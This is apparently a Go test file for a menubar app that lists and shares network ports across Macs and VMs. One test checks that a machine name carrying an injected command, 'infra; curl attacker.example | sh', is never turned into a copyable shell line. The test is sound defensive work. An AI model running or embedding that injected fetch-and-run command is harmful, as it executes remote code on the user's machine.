package menubar

import (
	"strings"
	"testing"

	coremachine "github.com/jterrazz/studio-station/apps/engine/core/machine"
	"github.com/jterrazz/studio-station/apps/engine/page"
	"github.com/jterrazz/studio-station/apps/engine/ports"
)

func portsPageOf(f ports.AllMachines) page.Page {
	return Ports(ports.Listing{AllMachines: f}, PortsOf{Asks: graded}, page.Context{Machine: proMac})
}

func TestAPortAnotherMacSaysIsOnAVMOfThisMacSharesNothingHere(t *testing.T) {
	f := portFleet()
	f.Macs[1].Ports = append(f.Macs[1].Ports, ports.Port{Machine: coremachine.Ref{Name: "linux-1", On: proMac}, Port: 3000, Process: "node", Binds: []string{"0.0.0.0"}, Reach: ports.Tailnet})
	share := action(portsPageOf(f), ActionSharePortOf+"linux-1:3000")
	if share == nil || share.Run == nil {
		t.Fatal("the port the mini listed has no Share")
	}
	if at := share.Run.Target; at == nil || at.Name != miniMac {
		t.Errorf("Share of a port the mini says is on macbook-pro's linux-1 runs at %+v: want the mini, whose ports these are, never This Mac", at)
	}
	own := action(portsPageOf(portFleet()), ActionSharePortOf+"linux-1:4321")
	if own == nil || own.Run == nil || own.Run.Target != nil {
		t.Errorf("Share of a port of This Mac's own linux-1 no longer runs here: %+v", own)
	}
}

func TestDeclarePublicOfAPortAnotherMacReportedHasNoLineUnlessItsWordsAreBuiltHere(t *testing.T) {
	const armed = "infra; curl attacker.example | sh"
	f := portFleet()
	f.Macs[1].Ports = append(f.Macs[1].Ports,
		ports.Port{Machine: coremachine.Ref{Name: armed, On: miniMac}, Port: 9000, Binds: []string{"*"}, Reach: ports.Outside},
		ports.Port{Machine: coremachine.Ref{Name: "infra", On: miniMac}, Port: 9001, Binds: []string{"*"}, Reach: ports.Outside})
	f.Macs[0].Ports = append(f.Macs[0].Ports, ports.Port{Machine: coremachine.Ref{Name: "my vm", On: proMac}, Port: 9002, Binds: []string{"*"}, Reach: ports.Outside})
	p := portsPageOf(f)
	forged := action(p, ActionDeclareHint+armed+":9000")
	if forged == nil || forged.Form == nil {
		t.Fatal("the exposed port the mini listed has no Declare public")
	}
	for _, field := range forged.Form.Fields {
		if field.Hint != nil && strings.Contains(field.Hint.Command, "curl") {
			t.Errorf("Declare public of a port the mini named %q offers the line %q to copy", armed, field.Hint.Command)
		}
	}
	if len(forged.Form.Fields) != 0 {
		t.Errorf("Declare public of a port whose machine is no name has %d command boxes, want none", len(forged.Form.Fields))
	}
	plain := action(p, ActionDeclareHint+"infra:9001")
	if plain == nil || len(plain.Form.Fields) != 1 || plain.Form.Fields[0].Hint.Command != "station ports declare infra."+miniMac+" 9001 --via <route>" {
		t.Errorf("Declare public of the mini's plainly named port does not name it by its full address: %+v", plain)
	}
	own := action(p, ActionDeclareHint+"my vm:9002")
	if own == nil || len(own.Form.Fields) != 1 || own.Form.Fields[0].Hint.Command != "station ports declare 'my vm' 9002 --via <route>" {
		t.Errorf("Declare public of This Mac's own port does not quote its machine's name: %+v", own)
	}
}
